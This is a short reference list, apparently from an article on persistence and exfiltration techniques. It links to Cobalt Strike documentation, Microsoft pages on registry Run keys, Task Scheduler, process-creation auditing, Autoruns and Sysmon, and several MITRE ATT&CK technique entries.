- Cobalt Strike — [Official Product Documentation](https://www.cobaltstrike.com/)
- Microsoft Learn — [Run and RunOnce Registry Keys](https://learn.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys) & [Task Scheduler](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page)
- MITRE ATT&CK — [T1547: Boot or Logon Autostart Execution](https://attack.mitre.org/techniques/T1547/), [T1053: Scheduled Task/Job](https://attack.mitre.org/techniques/T1053/), [T1071: Application Layer Protocol](https://attack.mitre.org/techniques/T1071/), [T1567: Exfiltration Over Web Service](https://attack.mitre.org/techniques/T1567/)
- MITRE ATT&CK — [T1543.001: Launch Agent](https://attack.mitre.org/techniques/T1543/001/), [T1543.002: Systemd Service](https://attack.mitre.org/techniques/T1543/002/), [T1136: Create Account](https://attack.mitre.org/techniques/T1136/)
- Microsoft Learn — [Audit Process Creation / Event 4688](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4688)
- Microsoft — [Sysinternals Autoruns](https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns) & [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
